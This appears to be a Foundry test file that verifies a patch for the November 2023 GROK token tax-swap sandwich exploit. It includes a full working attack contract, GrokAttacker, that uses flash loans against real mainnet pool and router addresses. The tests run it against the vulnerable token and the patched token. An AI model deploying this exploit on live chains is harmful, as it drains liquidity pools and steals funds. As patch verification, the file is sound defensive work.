// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the GROK token (Nov 2023) tax-swap sandwich.
//
// The fix (patch/fix.diff): GROK's automatic tax swap in _transfer() only runs when the
// GROK/WETH V2 pair has not traded yet in the current block (its blockTimestampLast is not
// block.timestamp). The swap sells the accrued tax with amountOutMin = 0, so it must not run
// against reserves the caller has just moved; in that case the tax is left for a later sell.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/GROK.sol)
// compiled with the on-chain contract's exact compiler settings; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-11-grok_exp --match-path test/grok_patch.sol -vv

interface IV2Pair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

Uni_Router_V2 constant G_ROUTER_V2 = Uni_Router_V2(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
Uni_Router_V3 constant G_ROUTER_V3 = Uni_Router_V3(0xE592427A0AEce92De3Edee1F18E0157C05861564);
IERC20 constant G_GROK = IERC20(0x8390a1DA07E376ef7aDd4Be859BA74Fb83aA02D5);
IERC20 constant G_WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
Uni_Pair_V3 constant G_WETH_FLASH_POOL = Uni_Pair_V3(0x109830a1AAaD605BbF02a9dFA7B0B92EC2FB7dAa);
Uni_Pair_V3 constant G_GROK_V3_POOL = Uni_Pair_V3(0x66bA59cBD09E75B209D1D7E8Cf97f4Ab34DA413B);
address constant G_GROK_V2_PAIR = 0x69c66BeAfB06674Db41b22CFC50c34A93b8d82a2;

/// The DeFiHackLabs attack from test/grok_exp.sol, moved into its own contract so it can run
/// against both versions. Same calls, same amounts.
contract GrokAttacker {
    function run() external {
        G_WETH_FLASH_POOL.flash(address(this), 0, 30_000_000_000_000_000_000, new bytes(1));
        G_WETH.transfer(msg.sender, G_WETH.balanceOf(address(this)));
    }

    function uniswapV3FlashCallback(uint256, uint256 amount1, bytes calldata) external {
        if (msg.sender == address(G_WETH_FLASH_POOL)) {
            G_GROK_V3_POOL.flash(address(this), 63_433_590_767_572_373, 0, new bytes(1));
            G_GROK.approve(address(G_ROUTER_V3), G_GROK.balanceOf(address(this)));
            G_ROUTER_V3.exactInputSingle(
                Uni_Router_V3.ExactInputSingleParams({
                    tokenIn: address(G_GROK),
                    tokenOut: address(G_WETH),
                    fee: 10_000,
                    recipient: address(this),
                    deadline: block.timestamp + 100,
                    amountIn: G_GROK.balanceOf(address(this)),
                    amountOutMinimum: 30 ether,
                    sqrtPriceLimitX96: 0
                })
            );
            G_WETH.transfer(address(G_WETH_FLASH_POOL), 30 ether + amount1);
        } else {
            G_WETH.approve(address(G_ROUTER_V2), type(uint256).max);
            G_GROK.approve(address(G_ROUTER_V2), type(uint256).max);
            G_GROK.approve(address(G_ROUTER_V3), type(uint256).max);
            address[] memory path = new address[](2);
            path[0] = address(G_GROK);
            path[1] = address(G_WETH);
            // sell first: push the GROK price down
            G_ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                30_695_631_768_482_954, 0, path, address(this), block.timestamp + 100
            );
            // top the token contract up over _taxSwapThreshold
            G_GROK.transfer(address(G_GROK), 2_737_958_999_089_419);
            // this sell makes GROK dump 30M of its own GROK into the pair (amountOutMin = 0)
            G_ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                30_000_000_000_000_000, 0, path, address(this), block.timestamp + 100
            );
            path[0] = address(G_WETH);
            path[1] = address(G_GROK);
            // buy back cheap, repay the GROK flash loan
            G_ROUTER_V2.swapTokensForExactTokens(
                64_067_926_675_248_097, G_WETH.balanceOf(address(this)), path, address(this), block.timestamp + 100
            );
            G_GROK.transfer(address(G_GROK_V3_POOL), G_GROK.balanceOf(address(this)));
            G_ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                30_000_000_000_000_000_000, 0, path, address(this), block.timestamp + 100
            );
        }
    }
}

contract GrokPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x8390a1da07e376ef7add4be859ba74fb83aa02d5.hex";
    uint256 constant TAX_SWAP_THRESHOLD = 69_000_000 * 1e9;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 18_538_679 - 1);
        vm.label(address(G_GROK), "GROK");
        vm.label(address(G_WETH), "WETH");
        vm.label(G_GROK_V2_PAIR, "GROK/WETH V2 pair");
    }

    function _applyPatch() internal {
        vm.etch(address(G_GROK), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _taxWallet() internal view returns (address) {
        // Ownable._owner is slot 0; GROK: _balances 1, _allowances 2, _isExcludedFromFee 3, bots 4, _taxWallet 5
        return address(uint160(uint256(vm.load(address(G_GROK), bytes32(uint256(5))))));
    }

    /// Control: the unpatched token lets the attacker sandwich its own tax swap.
    function test_vulnerable_taxSwapSandwichDrainsPool() public {
        uint256 pairWethBefore = G_WETH.balanceOf(G_GROK_V2_PAIR);
        uint256 grokTaxBefore = G_GROK.balanceOf(address(G_GROK));
        new GrokAttacker().run();
        uint256 profit = G_WETH.balanceOf(address(this));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: GROK contract tax balance before", grokTaxBefore, 9);
        emit log_named_decimal_uint("vulnerable: GROK contract tax balance after", G_GROK.balanceOf(address(G_GROK)), 9);
        emit log_named_decimal_uint("vulnerable: V2 pair WETH before", pairWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: V2 pair WETH after", G_WETH.balanceOf(G_GROK_V2_PAIR), 18);
        assertGt(profit, 26 ether, "vulnerable GROK should be exploited");
    }

    /// The same attack against the patched token: the tax swap no longer fires mid-attack,
    /// the round trip loses money and the attack reverts; nothing leaves the pair.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairWethBefore = G_WETH.balanceOf(G_GROK_V2_PAIR);
        uint256 pairGrokBefore = G_GROK.balanceOf(G_GROK_V2_PAIR);
        uint256 grokTaxBefore = G_GROK.balanceOf(address(G_GROK));
        uint256 taxWalletEthBefore = _taxWallet().balance;

        GrokAttacker attacker = new GrokAttacker();
        vm.expectRevert(bytes("TransferHelper: TRANSFER_FROM_FAILED"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker WETH", G_WETH.balanceOf(address(this)), 18);
        emit log_named_decimal_uint("patched: V2 pair WETH", G_WETH.balanceOf(G_GROK_V2_PAIR), 18);
        assertEq(G_WETH.balanceOf(address(this)), 0, "attacker must not profit");
        assertEq(G_WETH.balanceOf(address(attacker)), 0, "attacker must not profit");
        assertEq(G_WETH.balanceOf(G_GROK_V2_PAIR), pairWethBefore, "pair WETH unchanged");
        assertEq(G_GROK.balanceOf(G_GROK_V2_PAIR), pairGrokBefore, "pair GROK unchanged");
        assertEq(G_GROK.balanceOf(address(G_GROK)), grokTaxBefore, "tax balance not dumped");
        assertEq(_taxWallet().balance, taxWalletEthBefore, "no tax swap ran");
    }

    function _sell(address seller, uint256 amount) internal returns (uint256 wethOut) {
        address[] memory path = new address[](2);
        path[0] = address(G_GROK);
        path[1] = address(G_WETH);
        uint256 before = G_WETH.balanceOf(seller);
        vm.startPrank(seller);
        G_GROK.approve(address(G_ROUTER_V2), amount);
        G_ROUTER_V2.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, seller, block.timestamp);
        vm.stopPrank();
        wethOut = G_WETH.balanceOf(seller) - before;
    }

    /// The patched token still sells its tax: the first sell of a block triggers the tax swap
    /// as before, and later sells in the same block still go through (the tax just waits).
    function test_patched_taxSwapRunsOnFirstSellOfBlock() public {
        _applyPatch();
        // A fresh block in which the pair has not traded yet.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        (,, uint32 last) = IV2Pair(G_GROK_V2_PAIR).getReserves();
        assertTrue(last != uint32(block.timestamp), "pair untouched in this block");

        // Tax has accrued above the threshold; an honest holder sells.
        uint256 accrued = TAX_SWAP_THRESHOLD + 10_000_000 * 1e9;
        deal(address(G_GROK), address(G_GROK), accrued);
        address alice = makeAddr("alice");
        deal(address(G_GROK), alice, 2_000_000 * 1e9);
        address taxWallet = _taxWallet();
        uint256 taxEthBefore = taxWallet.balance;

        uint256 out1 = _sell(alice, 1_000_000 * 1e9);
        uint256 swapped = accrued - G_GROK.balanceOf(address(G_GROK));
        emit log_named_decimal_uint("patched: tax GROK swapped on first sell", swapped, 9);
        emit log_named_decimal_uint("patched: ETH to tax wallet", taxWallet.balance - taxEthBefore, 18);
        emit log_named_decimal_uint("patched: alice WETH from first sell", out1, 18);
        assertEq(swapped, 1_000_000 * 1e9, "tax swap sold min(amount, balance, maxTaxSwap)");
        assertGt(taxWallet.balance, taxEthBefore, "tax wallet received ETH");
        assertGt(out1, 0, "alice was paid");

        // Second sell in the same block: the pair already traded, so the tax swap waits.
        uint256 taxBalance = G_GROK.balanceOf(address(G_GROK));
        assertGt(taxBalance, TAX_SWAP_THRESHOLD, "still above the threshold");
        uint256 out2 = _sell(alice, 1_000_000 * 1e9);
        emit log_named_decimal_uint("patched: alice WETH from second sell", out2, 18);
        assertGt(out2, 0, "second sell still works");
        assertEq(G_GROK.balanceOf(address(G_GROK)), taxBalance, "tax swap deferred within the block");
        assertEq(G_GROK.balanceOf(alice), 0, "alice sold everything");

        // Next block: the deferred tax swap runs again on the first sell.
        vm.roll(block.number + 1);
        vm.warp(block.timestamp + 12);
        deal(address(G_GROK), alice, 500_000 * 1e9);
        _sell(alice, 500_000 * 1e9);
        assertEq(G_GROK.balanceOf(address(G_GROK)), taxBalance - 500_000 * 1e9, "tax swap resumes next block");
    }
}
